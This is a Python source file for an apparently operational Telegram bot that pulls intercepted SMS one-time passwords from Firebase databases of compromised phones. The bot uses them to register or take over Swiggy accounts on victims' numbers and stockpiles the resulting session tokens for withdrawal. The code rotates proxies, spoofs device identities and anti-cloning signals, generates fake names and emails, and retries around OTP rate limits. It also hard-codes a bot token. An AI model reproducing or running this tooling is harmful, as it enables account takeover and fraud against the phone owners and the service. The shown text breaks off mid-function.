#!/usr/bin/env python3
"""Swiggy Auto Bot v5 — Single-File Edition (Private DM Only + Admin Menu + Broadcast + Add Admin + ON/OFF Toggle + Limit-Hit Auto-Retry)."""
from __future__ import annotations
import asyncio, base64, contextvars, io, json, logging, os, random, re, secrets, sys, time, urllib.parse, warnings, zipfile
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional, Tuple
import aiohttp

from telegram import (Update, ReplyKeyboardMarkup, KeyboardButton,
                      InlineKeyboardButton, InlineKeyboardMarkup, BotCommand)
from telegram.error import BadRequest
from telegram.ext import (Application, CommandHandler, MessageHandler,
                          CallbackQueryHandler, ContextTypes, filters)

warnings.filterwarnings("ignore", category=RuntimeWarning)

# ─── CONFIG ───
_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
FIREBASE_CONF_FILE = os.path.join(_BASE_DIR, "firebase_conf.json")
ADMIN_CHAT_FILE = os.path.join(_BASE_DIR, "admin_chat.txt")
USERS_FILE = os.path.join(_BASE_DIR, "bot_users.json")
ADMINS_FILE = os.path.join(_BASE_DIR, "admins.json")
STALE_FILE = os.path.join(_BASE_DIR, "stale_numbers.json")
PROXIES_FILE = os.path.join(_BASE_DIR, "proxies.json")
LOCKED_FILE = os.path.join(_BASE_DIR, "locked_phones.json")
LIMIT_HITS_FILE = os.path.join(_BASE_DIR, "limit_hits.json")

BOT_TOKEN = os.getenv("BOT_TOKEN", "8880114377:AAH9mnEdvpw7m2lXhyz6MO15773X1f9d4Wo").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN")

DEFAULT_ADMIN_IDS = {int(x) for x in os.getenv("ADMIN_IDS", "8053042225").split(",") if x.strip().isdigit()}
ADMIN_IDS: set = set(DEFAULT_ADMIN_IDS)

SIGNUP_NAME = "GBX"
SEND_CONCURRENCY = int(os.getenv("SEND_CONCURRENCY", "4"))
SEND_COOLDOWN = float(os.getenv("SEND_COOLDOWN", "0.35"))
SMS_WAIT_TIMEOUT = float(os.getenv("SMS_WAIT_TIMEOUT", "45"))
PROGRESS_EDIT_EVERY = int(os.getenv("PROGRESS_EDIT_EVERY", "6"))
ONLINE_MAX_AGE_SEC = int(os.getenv("ONLINE_MAX_AGE_SEC", "1800"))
ONLY_ONLINE = os.getenv("ONLY_ONLINE", "1") == "1"
PROXY_LIST: List[str] = [p.strip() for p in os.getenv("PROXY_LIST", "").split(",") if p.strip()]
PANEL_OTP_BASE = os.getenv("PANEL_OTP_BASE", "").strip()
PANEL_OTP_KEY = os.getenv("PANEL_OTP_KEY", "").strip()
PANEL_OTP_ENABLED = bool(PANEL_OTP_BASE and PANEL_OTP_KEY)

JSON_STORE_DIR = os.getenv("JSON_STORE_DIR", os.path.join(_BASE_DIR, "swiggy_json_store"))
JSON_READY = os.path.join(JSON_STORE_DIR, "ready")
JSON_DONE = os.path.join(JSON_STORE_DIR, "withdrawn")
DONE_LIST = os.path.join(JSON_STORE_DIR, "done_numbers.txt")

logging.basicConfig(format="%(asctime)s  %(levelname)-8s  %(message)s", datefmt="%H:%M:%S", level=logging.INFO)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
LOCK_INTERVAL_SEC = 3 * 3600  # 3 hours

LIMIT_ERROR_MARKERS = (
    "too many otp requests",
    "reached the daily limit for otp",
    "daily limit for otp requests",
    "please try again after a few hours",
)

DONE_PHONES: set = set()
STALE_NUMBERS: set = set()
active_sessions: Dict[str, Dict] = {}
_proxy_i = 0
_BAD_PROXIES: Dict[str, float] = {}
_proxy_ctx = contextvars.ContextVar("swiggy_proxy", default="")
_proxy_pool_ctx = contextvars.ContextVar("swiggy_proxy_pool", default=None)
_jar_ctx = contextvars.ContextVar("swiggy_jar", default=None)

PROFILE_BASE_URL = "https://profile.swiggy.com"
DEVICE_POOL = [
    {"vendor": "GOOGLE", "hardware": "Pixel 8", "ver": "1940", "sw": "4.140.0"},
    {"vendor": "SAMSUNG", "hardware": "SM-S921B", "ver": "1942", "sw": "4.140.1"},
    {"vendor": "ONEPLUS", "hardware": "CPH2573", "ver": "1938", "sw": "4.139.0"},
]
CLONING_SIGNALS_DATA = {"appFilesDirPathInvalid": 0, "developerModeEnabled": 1, "deviceModelVmos": 0, "emulatorStatus": 0, "packageName": "in.swiggy.android", "workProfileEnabled": 0}
RANDOM_NAMES = ["Rahul Sharma","Amit Kumar","Priya Singh","Neha Patel","Vikram Rao","Ananya Gupta","Rohit Verma","Sneha Nair","Arjun Mehta","Kavya Iyer","Suresh Reddy","Pooja Joshi","Manish Yadav","Divya Pillai","Karan Malhotra"]

PATH_MAP = {
    "clients":           {"root": "clients",                  "msg": "messages/{id}"},
    "Verify_Device":     {"root": "Verify_Device",            "msg": "messages/{id}"},
    "user_data":         {"root": "user_data",                "msg": "user_sms/{id}"},
    "All_Users":         {"root": "All_Users/CallForwarding", "msg": "user_sms/{id}"},
    "callForwarding":    {"root": "callForwarding",           "msg": "smsLogs/{id}"},
    "registeredDevices": {"root": "registeredDevices",        "msg": "smsLogs/{id}"},
    "users":             {"root": "users",                    "msg": "messages/{id}"},
    "devices":           {"root": "devices",                  "msg": "messages/{id}"},
    "All_User/commands": {"root": "All_User/commands",        "msg": "messages/{id}"},
    "bookings":          {"root": "bookings",                 "msg": "messages/{id}"},
}
PRIORITY_KEYS = ["clients", "registeredDevices", "callForwarding", "Verify_Device", "user_data", "All_Users", "users", "devices", "All_User", "bookings"]
SPAM_PATTERNS = ["join telegram channel for free firebase", "free firebase and otp pannels", "t.me/+twbv9wddowkwmgm1", "free otp pannels"]
_DB_STRUCT_CACHE: Dict[str, Dict[str, str]] = {}

# Bot runtime state
batch_running = False
batch_stop_requested = False
batch_task: Optional[asyncio.Task] = None
batch_snapshot: Dict[str, Any] = {}
bot_users: Dict[int, Dict] = {}
_user_locks: Dict[int, asyncio.Lock] = {}
_locks_guard = asyncio.Lock()

locked_phones: List[str] = []
limit_hits: Dict[str, Dict[str, Any]] = {}  # phone -> {fb_url, client_id, reason, updated_at}
automation_enabled = True
lock_loop_task: Optional[asyncio.Task] = None
schedule_task: Optional[asyncio.Task] = None
schedule_target_dt: Optional[datetime] = None

# ─── PERSISTENCE HELPERS ───
def load_admins() -> None:
    global ADMIN_IDS
    ADMIN_IDS = set(DEFAULT_ADMIN_IDS)
    if os.path.isfile(ADMINS_FILE):
        try:
            with open(ADMINS_FILE) as f:
                raw = json.load(f) or []
            for x in raw:
                if str(x).isdigit():
                    ADMIN_IDS.add(int(x))
        except Exception as e:
            log.warning(f"load admins: {e}")

def save_admins() -> None:
    try:
        with open(ADMINS_FILE, "w") as f:
            json.dump(sorted(ADMIN_IDS), f, indent=2)
    except Exception as e:
        log.warning(f"save admins: {e}")

def load_locked_phones() -> None:
    global locked_phones
    if os.path.isfile(LOCKED_FILE):
        try:
            with open(LOCKED_FILE) as f:
                raw = json.load(f) or []
            locked_phones = list(dict.fromkeys(str(x) for x in raw if x))
        except Exception:
            locked_phones = []

def save_locked_phones() -> None:
    try:
        with open(LOCKED_FILE, "w") as f:
            json.dump(list(dict.fromkeys(locked_phones)), f, indent=2)
    except Exception as e:
        log.warning(f"save locked: {e}")

def load_limit_hits() -> None:
    global limit_hits
    if os.path.isfile(LIMIT_HITS_FILE):
        try:
            with open(LIMIT_HITS_FILE) as f:
                limit_hits = json.load(f) or {}
        except Exception:
            limit_hits = {}

def save_limit_hits() -> None:
    try:
        with open(LIMIT_HITS_FILE, "w") as f:
            json.dump(limit_hits, f, indent=2)
    except Exception as e:
        log.warning(f"save limit hits: {e}")

def is_limit_error(msg: str) -> bool:
    low = (msg or "").lower()
    return any(m in low for m in LIMIT_ERROR_MARKERS)

def record_limit_hit(phone: str, fb_url: str, client_id: str, reason: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if not ph:
        return
    limit_hits[ph] = {
        "fb_url": fb_url,
        "client_id": client_id,
        "reason": str(reason)[:160],
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }
    save_limit_hits()

def clear_limit_hit(phone: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if ph in limit_hits:
        limit_hits.pop(ph, None)
        save_limit_hits()

async def _safe_edit(query, text: str, parse_mode: str = "Markdown", reply_markup=None):
    try:
        await query.edit_message_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
    except BadRequest as e:
        if "not modified" not in str(e).lower():
            log.warning(f"edit error: {e}")
    except Exception as e:
        log.warning(f"edit err: {e}")

# ─── CORE HELPERS ───
def is_spam(text: str) -> bool:
    clean = re.sub(r"\s+", " ", text or "").strip().lower()
    return any(p in clean for p in SPAM_PATTERNS)

def extract_phone_from_device(dev: Dict[str, Any]) -> Optional[str]:
    if not isinstance(dev, dict):
        return None
    direct = dev.get("mobNo") or dev.get("mobile") or dev.get("phoneNumber") or dev.get("number") or dev.get("phone")
    if direct and str(direct).strip() not in ("", "—", "-", "null", "None"):
        return str(direct).strip()
    sims = dev.get("sims") or dev.get("simInfo") or []
    if isinstance(sims, dict):
        sims = list(sims.values())
    if isinstance(sims, list):
        for sim in sims:
            if isinstance(sim, dict):
                num = sim.get("phoneNumber") or sim.get("number") or sim.get("line1Number") or sim.get("mobile")
                if num and str(num).strip() not in ("", "—", "-", "null", "None"):
                    return str(num).strip()
    return None

@dataclass
class PhoneTask:
    phone: str
    fb_url: str
    device_id: str
    since_ms: int = 0
    pending: Dict = field(default_factory=dict)
    sent_ok: bool = False
    send_error: str = ""
    session: Optional[Dict] = None
    fail_reason: str = ""
    seen_msg_ids: set = field(default_factory=set)
    retried: bool = False
    consumed_msg_id: Optional[int] = None
    was_registered: Optional[bool] = None
    claims: List[Dict] = field(default_factory=list)

# ─── STORE ───
def _ensure_store() -> None:
    os.makedirs(JSON_READY, exist_ok=True); os.makedirs(JSON_DONE, exist_ok=True)

def load_done_phones() -> set:
    _ensure_store(); phones = set()
    if os.path.exists(DONE_LIST):
        with open(DONE_LIST, encoding="utf-8") as fh:
            for line in fh:
                ph = _clean_phone(line.strip())
                if ph: phones.add(ph)
    for folder in (JSON_READY, JSON_DONE):
        if not os.path.isdir(folder): continue
        for name in os.listdir(folder):
            if not name.endswith(".txt"): continue
            ph = _clean_phone(name.split("_", 1)[0])
            if ph: phones.add(ph)
    DONE_PHONES.clear(); DONE_PHONES.update(phones)
    log.info(f"done phones {len(DONE_PHONES)}")
    return DONE_PHONES

def mark_phone_done(phone: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if not ph or ph in DONE_PHONES: return
    DONE_PHONES.add(ph); _ensure_store()
    with open(DONE_LIST, "a", encoding="utf-8") as fh: fh.write(ph + "\n")

def load_stale() -> None:
    global STALE_NUMBERS
    if os.path.isfile(STALE_FILE):
        try:
            with open(STALE_FILE, encoding="utf-8") as fh: STALE_NUMBERS = set(json.load(fh) or [])
        except Exception: STALE_NUMBERS = set()

def mark_stale(phone: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if not ph: return
    STALE_NUMBERS.add(ph)
    try:
        with open(STALE_FILE, "w", encoding="utf-8") as fh: json.dump(sorted(STALE_NUMBERS), fh)
    except Exception: pass

def store_session_txt(phone: str, body: str) -> str:
    _ensure_store()
    path = os.path.join(JSON_READY, f"{phone}_{int(time.time() * 1000)}.txt")
    with open(path, "w", encoding="utf-8") as fh: fh.write(phone + "\n" + body.strip() + "\n")
    mark_phone_done(phone); log.info(f"stored json {path}"); return path

def ready_json_files() -> List[str]:
    _ensure_store()
    return sorted(os.path.join(JSON_READY, n) for n in os.listdir(JSON_READY) if n.endswith(".txt"))

def ready_json_count() -> int: return len(ready_json_files())

def take_json_files(qty: int) -> List[str]:
    _ensure_store(); picked = ready_json_files()[:qty]; moved = []
    for src in picked:
        dest = os.path.join(JSON_DONE, os.path.basename(src))
        os.replace(src, dest); moved.append(dest)
    return moved

def wipe_store() -> Dict[str, int]:
    _ensure_store(); counts = {"numbers": 0, "ready": 0, "withdrawn": 0}
    if os.path.exists(DONE_LIST):
        try:
            with open(DONE_LIST, encoding="utf-8") as fh: counts["numbers"] = sum(1 for line in fh if line.strip())
        except Exception: pass
        try: os.remove(DONE_LIST)
        except Exception: open(DONE_LIST, "w").close()
    DONE_PHONES.clear()
    for folder, key in ((JSON_READY, "ready"), (JSON_DONE, "withdrawn")):
        if not os.path.isdir(folder): continue
        for name in os.listdir(folder):
            path = os.path.join(folder, name)
            if os.path.isfile(path):
                try: os.remove(path); counts[key] += 1
                except Exception: pass
    active_sessions.clear(); log.info(f"store wiped {counts}"); return counts

# ─── FIREBASE URL (FIXED — NO SPLITTING ON REGIONAL SUBDOMAINS) ───
_FB_REGIONS = ("us-central1","us-east1","us-east4","us-west1","us-west2","europe-west1","europe-west2","europe-west3","europe-west6","asia-southeast1","asia-southeast2","asia-northeast1","asia-northeast2","asia-south1","asia-east1","asia-east2","australia-southeast1","southamerica-east1")
_FB_HOST_SUFFIXES = (".firebaseio.com", ".firebasedatabase.app")

def parse_panel_link(link: str) -> Optional[str]:
    if not link: return None
    link = re.sub(r'^\d+\.?\s*', '', link.strip())
    if link.startswith("https://") and ("firebaseio.com" in link or "firebasedatabase.app" in link):
        return link if link.endswith("/") else link + "/"
    if "firebaseio.com" in link or "firebasedatabase.app" in link:
        if not link.startswith("http"): link = "https://" + link
        return link if link.endswith("/") else link + "/"
    try:
        parsed = urllib.parse.urlparse(link); qs = urllib.parse.parse_qs(parsed.query)
        if "s" not in qs: return None
        s_param = qs["s"][0] + "=" * ((4 - len(qs["s"][0]) % 4) % 4)
        decoded = base64.b64decode(s_param).decode("utf-8")
        if "|||" in decoded: decoded = decoded.split("|||")[0]
        if not decoded.startswith("http"): decoded = "https://" + decoded
        return decoded if decoded.endswith("/") else decoded + "/"
    except Exception: return None

def _normalize_fb_url(url: str) -> str:
    url = (url or "").strip().strip("`").strip('"').strip("'")
    if not url: raise ValueError("empty URL")
    if "?s=" in url or "&s=" in url:
        decoded = parse_panel_link(url)
        if decoded: return _normalize_fb_url(decoded)
    if re.fullmatch(r"[a-z0-9][a-z0-9-]*", url, re.I):
        low = url.lower()
        for region in _FB_REGIONS:
            if low.endswith(f"-{region}"): return f"https://{url}.firebasedatabase.app"
        return f"https://{url}-default-rtdb.firebaseio.com"
    if not url.startswith(("http://", "https://")):
        if "firebaseio" in url or "firebasedatabase" in url: url = "https://" + url.lstrip("/")
        else: raise ValueError(f"not a Firebase URL: {url[:60]}")
    p = urllib.parse.urlparse(url); host = (p.netloc or "").lower().strip("/")
    if not host: raise ValueError(f"invalid URL: {url[:60]}")
    if host.endswith(".firebaseio"): host = host + ".com"
    if not any(host.endswith(s) for s in _FB_HOST_SUFFIXES): raise ValueError(f"not a Firebase URL: {host[:60]}")
    return f"https://{host}"

def extract_urls_from_text(text: str) -> List[str]:
    urls: List[str] = []
    full_pat = re.compile(
        r"https?://(?:[a-zA-Z0-9\-]+\.)+(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
        re.IGNORECASE,
    )
    masked_text = text
    for m in full_pat.finditer(text):
        u = m.group(0).strip().rstrip(".,;:!?)$'\"")
        if not u.endswith("/"): u += "/"
        urls.append(u)
        start, end = m.span()
        masked_text = masked_text[:start] + (" " * (end - start)) + masked_text[end:]
    bare_pat = re.compile(
        r"\b(?:[a-zA-Z0-9\-]+\.)+(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
        re.IGNORECASE,
    )
    for m in bare_pat.finditer(masked_text):
        u = "https://" + m.group(0).strip().rstrip(".,;:!?)$'\"")
        if not u.endswith("/"): u += "/"
        urls.append(u)
    sref_pat = re.compile(r"https?://[^\s]+\?s=[A-Za-z0-9+/=%]+")
    for m in sref_pat.findall(text):
        urls.append(m.strip().rstrip(".,;:!?)$'\""))
    return list(dict.fromkeys(urls))

def _collect_panels_from_text(text: str) -> List[str]:
    out: List[str] = []
    for raw in text.splitlines():
        raw = raw.strip()
        if not raw: continue
        extracted = extract_urls_from_text(raw)
        if extracted:
            for e in extracted:
                p = parse_panel_link(e) or e
                if p: out.append(p)
            continue
        u = parse_panel_link(raw)
        if u: out.append(u)
    return list(dict.fromkeys(out))

# ─── UTIL HELPERS ───
def _random_device_id() -> str: return secrets.token_hex(8)
def _random_email(name: str = "") -> str:
    slug = re.sub(r"[^a-z]", "", (name or "user").lower())[:10] or "swiggyuser"
    return f"{slug}{random.randint(10000, 99999)}@gmail.com"

def _decode_token_payload(jwt_str: str) -> Dict[str, Any]:
    try:
        chunks = str(jwt_str or "").strip().split(".")
        if len(chunks) < 2: return {}
        pad = chunks[1] + "=" * (4 - len(chunks[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(pad.encode("utf-8")).decode("utf-8", errors="ignore"))
    except Exception: return {}

def _fetch_user_id_from_jwt(jwt_str: str) -> Optional[str]:
    if not jwt_str: return None
    payload = _decode_token_payload(jwt_str); uid = payload.get("user_id")
    if uid is not None and str(uid).strip() not in ("", "0", "None", "null"): return str(uid).strip()
    for k in ("customerId","customer_id","userId","sub","uid","id"):
        val = payload.get(k)
        if val is not None and str(val).strip() not in ("", "0", "None", "null"): return str(val).strip()
    return None

def _clean_phone(s: Any) -> Optional[str]:
    if s is None: return None
    num = re.sub(r"[^\d]", "", str(s).split('-')[0].split('|')[0])
    if len(num) == 12 and num.startswith("91"): num = num[2:]
    elif len(num) == 11 and num.startswith("0"): num = num[1:]
    if len(num) == 10 and num[0] in "6789": return num
    return None

def _short(fb_url: str) -> str:
    try: return fb_url.split("//", 1)[1].split(".", 1)[0]
    except Exception: return fb_url[:20]

def _extract_ts_ms(value: Any) -> int:
    if value is None or value == "" or isinstance(value, bool): return 0
    if isinstance(value, (int, float)):
        v = int(value); return v * 1000 if 0 < v < 10_000_000_000 else v
    try:
        v = int(float(str(value).strip())); return v * 1000 if 0 < v < 10_000_000_000 else v
    except (ValueError, TypeError): pass
    try: return int(datetime.fromisoformat(str(value).strip().replace("Z", "+00:00")).timestamp() * 1000)
    except Exception: return 0

def _check_online(info: Dict) -> Optional[bool]:
    if not isinstance(info, dict): return None
    now_ms = int(time.time() * 1000); cutoff = now_ms - ONLINE_MAX_AGE_SEC * 1000
    for key in ("lastSeen","last_seen","lastSeenAt","lastActive","last_active","lastOnline","last_online","updatedAt","updated_at","lastPing","last_ping","lastupdate"):
        if key in info:
            ts = _extract_ts_ms(info[key])
            if ts > 0: return ts >= cutoff
    online_flags = {"true", "online", "connected", "1", "yes", "active", "green"}
    offline_flags = {"false", "offline", "disconnected", "0", "no", "inactive", "red"}
    for key in ("status","Status","online","Online","is_online","isOnline","connection","state","active"):
        if key in info:
            v = info[key]
            if isinstance(v, bool): return v
            if isinstance(v, (int, float)): return bool(v)
            if isinstance(v, str):
                low = v.lower().strip()
                if low in online_flags: return True
                if low in offline_flags: return False
    for nest in ("Info","info","deviceInfo","DeviceInfo","meta","Meta","device"):
        sub = info.get(nest)
        if isinstance(sub, dict):
            r = _check_online(sub)
            if r is not None: return r
    return None

def _is_online(info: Dict) -> bool:
    r = _check_online(info); return True if r is None else r

def _build_dynamic_headers(device_id: Optional[str] = None) -> Dict[str, str]:
    chosen = secrets.choice(DEVICE_POOL); rand_uuid = str(device_id or secrets.token_hex(8))
    return {"user-agent": "Swiggy-Android", "content-type": "application/json; charset=utf-8", "accept": "application/json; charset=utf-8", "version-code": chosen["ver"], "app-version": chosen["sw"], "manufacturer": chosen["vendor"], "model-name": chosen["hardware"], "swuid": rand_uuid, "deviceid": rand_uuid}

def canonical_session(session: Dict) -> Dict[str, str]:
    if not isinstance(session, dict): session = {}
    tid = str(session.get("tid") or session.get("token") or "")
    token = str(session.get("token") or session.get("tid") or "")
    cid = (session.get("customerId") or session.get("userid") or session.get("user_id") or session.get("customer_id") or _fetch_user_id_from_jwt(tid) or "")
    cid_s = str(cid).strip()
    if cid_s in ("0", "None", "null"): cid_s = ""
    return {"customerId": cid_s, "deviceId": str(session.get("deviceId") or session.get("device_id") or "").strip(), "mobile": str(session.get("mobile") or session.get("phone") or "").strip(), "sid": str(session.get("sid") or "").strip(), "tid": tid, "token": token}

def session_json_text(session: Dict) -> str:
    return json.dumps(canonical_session(session), indent=4, ensure_ascii=False)

# ─── PROXY ───
def _mark_bad_proxy(proxy_url: Optional[str], cooldown_sec: int = 300) -> None:
    if not proxy_url: return
    _BAD_PROXIES[proxy_url] = time.monotonic() + cooldown_sec

def _split_proxy_auth(proxy_url: Optional[str]) -> Tuple[Optional[str], Optional[aiohttp.BasicAuth]]:
    if not proxy_url: return None, None
    raw = proxy_url.strip()
    if raw.startswith("https://"): raw = "http://" + raw[len("https://"):]
    try:
        parsed = urllib.parse.urlsplit(raw)
        if parsed.username is not None or parsed.password is not None:
            user = urllib.parse.unquote(parsed.username or "")
            pw = urllib.parse.unquote(parsed.password or "")
            return f"{parsed.scheme or 'http'}://{parsed.hostname or ''}{f':{parsed.port}' if parsed.port else ''}", aiohttp.BasicAuth(user, pw)
    except Exception:
        pass
    return raw, None

def _sticky_proxy(phone: str) -> Optional[str]:
    if not PROXY_LIST: return None
    raw = PROXY_LIST[0].strip()
    if raw.startswith("https://"): raw = "http://" + raw[len("https://"):]
    m = re.match(r"(https?://)([^:@/]+)(:)([^@]+)@(.+)$", raw)
    if not m: return raw
    scheme, user, colon, pw, host = m.groups()
    host_only, _, port_str = host.partition(":")
    try: port_int = int(port_str) if port_str else 0
    except ValueError: port_int = 0
    if not (10000 <= port_int <= 19999): return raw
    digits = re.sub(r"\D", "", str(phone)) or "10000"
    port = 10000 + (int(digits) % 10000); sid = digits[:12] or "1"
    return f"{scheme}{user.split(';sessid.')[0]};sessid.{sid}{colon}{pw}@{host_only}:{port}"

def _next_proxy(attempt: int = 0) -> Optional[str]:
    global _proxy_i
    now = time.monotonic()
    raw_pool = list(_proxy_pool_ctx.get() or PROXY_LIST)
    pool = [p for p in raw_pool if _BAD_PROXIES.get(p, 0) <= now] or raw_pool
    pinned = _proxy_ctx.get()
    if pinned and attempt == 0 and _BAD_PROXIES.get(pinned, 0) <= now: return pinned
    if not pool: return pinned or None
    if pinned and len(pool) > 1:
        others = [p for p in pool if p != pinned]
        p = others[(_proxy_i + attempt) % len(others)]
    else: p = pool[_proxy_i % len(pool)]
    _proxy_i += 1
    if p.startswith("https://"): p = "http://" + p[len("https://"):]
    return p

def _normalize_proxy(line: str) -> Optional[str]:
    line = (line or "").strip().strip("`").strip('"').strip("'")
    if not line: return None
    low = line.lower()
    for scheme in ("https://", "http://", "socks5://", "socks4://"):
        if low.startswith(scheme):
            real = scheme[:-3]
            if real == "https": real = "http"
            return f"{real}://{line[len(scheme):]}"
    parts = line.split(":")
    if len(parts) == 4 and parts[1].isdigit():
        h, p, u, pw = parts; return f"http://{u}:{pw}@{h}:{p}"
    if "@" in line: return f"http://{line}"
    if len(parts) == 2 and parts[1].isdigit(): return f"http://{line}"
    return None

def _save_proxy_file(items: List[str]) -> None:
    try:
        with open(PROXIES_FILE, "w") as f: json.dump({"proxies": list(items)}, f, indent=2)
    except Exception as e: log.warning(f"save proxies: {e}")

def load_proxies_into_memory() -> List[str]:
    items: List[str] = []; file_loaded = False
    if os.path.isfile(PROXIES_FILE):
        try:
            with open(PROXIES_FILE) as f: data = json.load(f)
            if isinstance(data, list): items.extend(str(x) for x in data if x); file_loaded = True
            elif isinstance(data, dict) and "proxies" in data: items.extend(str(x) for x in data["proxies"] if x); file_loaded = True
        except Exception: pass
    if not file_loaded:
        env_raw = os.getenv("PROXY_LIST", "").strip()
        if env_raw: items.extend(p.strip() for p in env_raw.split(",") if p.strip())
    seen = set(); merged: List[str] = []
    for item in items:
        n = _normalize_proxy(item)
        if n and n not in seen: seen.add(n); merged.append(n)
    PROXY_LIST.clear(); PROXY_LIST.extend(merged)
    log.info(f"loaded {len(PROXY_LIST)} proxies"); return PROXY_LIST

def proxy_add(line: str) -> Tuple[bool, str]:
    n = _normalize_proxy(line)
    if not n: return False, f"invalid proxy format: {line[:60]}"
    if n in PROXY_LIST: return False, "already exists"
    PROXY_LIST.append(n); _save_proxy_file(PROXY_LIST); return True, n

def proxy_remove(idx: int) -> Tuple[bool, str]:
    if not (0 <= idx < len(PROXY_LIST)): return False, "invalid index"
    removed = PROXY_LIST.pop(idx); _save_proxy_file(PROXY_LIST); return True, removed

def proxy_clear() -> None:
    PROXY_LIST.clear(); _BAD_PROXIES.clear(); _save_proxy_file(PROXY_LIST)

def proxy_list() -> List[str]: return list(PROXY_LIST)

def mask_proxy(p: str) -> str:
    try:
        if "@" in p:
            scheme, rest = p.split("://", 1); auth, hostport = rest.rsplit("@", 1)
            if ":" in auth:
                user, _pw = auth.split(":", 1); return f"{scheme}://{user}:***@{hostport}"
    except Exception: pass
    return p

# ─── HTTP ───
async def _http_json(method, url, *, headers=None, params=None, json_body=None, timeout=20, use_proxy=True) -> Tuple[int, Dict]:
    last_status, last_data = 0, {}
    pool = _proxy_pool_ctx.get() or PROXY_LIST
    has_proxies = bool(use_proxy and (pool or _proxy_ctx.get()))
    attempts = max(4, min(8, len(pool) + 2)) if has_proxies else 2
    for attempt in range(attempts):
        raw_proxy = _next_proxy(attempt) if has_proxies else None
        proxy_url, proxy_auth = _split_proxy_auth(raw_proxy)
        try:
            jar = _jar_ctx.get()
            if jar is None: jar = aiohttp.CookieJar(unsafe=True); _jar_ctx.set(jar)
            async with aiohttp.ClientSession(cookie_jar=jar, connector=aiohttp.TCPConnector(ssl=False, limit=20), trust_env=False) as http:
                kw = dict(headers=headers or {}, params=params, json=json_body, timeout=aiohttp.ClientTimeout(total=min(timeout, 18), sock_connect=8, sock_read=12))
                if proxy_url:
                    kw["proxy"] = proxy_url
                    if proxy_auth: kw["proxy_auth"] = proxy_auth
                async with http.request(method, url, **kw) as resp:
                    raw = await resp.read()
                    try: data = json.loads(raw.decode("utf-8", errors="ignore")) if raw else {}
                    except Exception: data = {}
                    if not isinstance(data, dict): data = {"_raw": str(data)[:200]}
                    ht = resp.headers.get("token") or resp.headers.get("Token") or resp.headers.get("x-swiggy-auth") or ""
                    if not ht:
                        for _hk, hv in resp.headers.items():
                            if isinstance(hv, str) and "eyJ" in hv: ht = hv[hv.find("eyJ"):].split(";")[0].strip(); break
                    if ht: data["_hdr_token"] = ht
                    if resp.headers.get("tid") or resp.headers.get("Tid"): data["_hdr_tid"] = resp.headers.get("tid") or resp.headers.get("Tid")
                    if resp.headers.get("sid") or resp.headers.get("Sid"): data["_hdr_sid"] = resp.headers.get("sid") or resp.headers.get("Sid")
                    if resp.status == 407:
                        _mark_bad_proxy(raw_proxy, 900); last_status, last_data = resp.status, data
                        if attempt + 1 < attempts: await asyncio.sleep(0.3); continue
                    if resp.status in (403, 429, 502, 503, 520, 521, 522, 524):
                        if resp.status == 403: _mark_bad_proxy(raw_proxy, 90)
                        last_status, last_data = resp.status, data
                        if attempt + 1 < attempts: await asyncio.sleep(0.5 + 0.3 * attempt); continue
                    return resp.status, data
        except Exception as e:
            err_str = str(e)
            if any(k in err_str for k in ("407", "Connect call failed", "Cannot connect to host", "Proxy")):
                _mark_bad_proxy(raw_proxy, 600)
            last_status, last_data = 0, {"error": err_str}
            await asyncio.sleep(0.4 + 0.2 * attempt)
    return last_status, last_data

async def _http_raw(method, url, *, headers=None, params=None, json_body=None, timeout=30, use_proxy=True) -> Tuple[int, Any]:
    last_status, last_data = 0, None
    pool = _proxy_pool_ctx.get() or PROXY_LIST
    has_proxies = bool(use_proxy and (pool or _proxy_ctx.get()))
    attempts = max(3, min(6, len(pool) + 1)) if has_proxies else 2
    for attempt in range(attempts):
        raw_proxy = _next_proxy(attempt) if has_proxies else None
        proxy_url, proxy_auth = _split_proxy_auth(raw_proxy)
        try:
            async with aiohttp.ClientSession(cookie_jar=aiohttp.CookieJar(unsafe=True), connector=aiohttp.TCPConnector(ssl=False, limit=20), trust_env=False) as http:
                kw = dict(headers=headers or {"User-Agent": "Mozilla/5.0"}, params=params, json=json_body, timeout=aiohttp.ClientTimeout(total=min(timeout, 18), sock_connect=8, sock_read=12))
                if proxy_url:
                    kw["proxy"] = proxy_url
                    if proxy_auth: kw["proxy_auth"] = proxy_auth
                async with http.request(method, url, **kw) as resp:
                    if resp.status == 423: return 423, None
                    raw = await resp.read()
                    try: data = json.loads(raw.decode("utf-8", errors="ignore")) if raw else None
                    except Exception: data = None
                    if resp.status in (403, 407, 429, 502, 503) and attempt + 1 < attempts:
                        if resp.status == 407: _mark_bad_proxy(raw_proxy, 900)
                        await asyncio.sleep(0.5); continue
                    return resp.status, data
        except Exception as e:
            err_str = str(e)
            if any(k in err_str for k in ("407", "Connect call failed", "Cannot connect to host", "Proxy")):
                _mark_bad_proxy(raw_proxy, 600)
            await asyncio.sleep(0.3)
    return last_status, last_data

# ─── FIREBASE READ & DYNAMIC STRUCTURE DETECTION ───
async def detect_db_structure(fb_url: str, auth_key: str = "") -> Dict[str, str]:
    base = fb_url.rstrip("/")
    if base in _DB_STRUCT_CACHE: return _DB_STRUCT_CACHE[base]
    params: Dict[str, str] = {"shallow": "true"}
    if auth_key: params["auth"] = auth_key
    status, shallow_data = await _http_raw("GET", f"{base}/.json", params=params, timeout=10, use_proxy=False)
    if status != 200 or not isinstance(shallow_data, dict):
        return {"root": "clients", "msg": "messages/{id}"}
    for key in PRIORITY_KEYS:
        if key in shallow_data:
            map_key = "All_User/commands" if key == "All_User" else key
            resolved = PATH_MAP[map_key]
            _DB_STRUCT_CACHE[base] = resolved
            return resolved
    for key in shallow_data.keys():
        if key not in ("messages", "commands", "smsLogs", "user_sms"):
            resolved = {"root": key, "msg": "messages/{id}"}
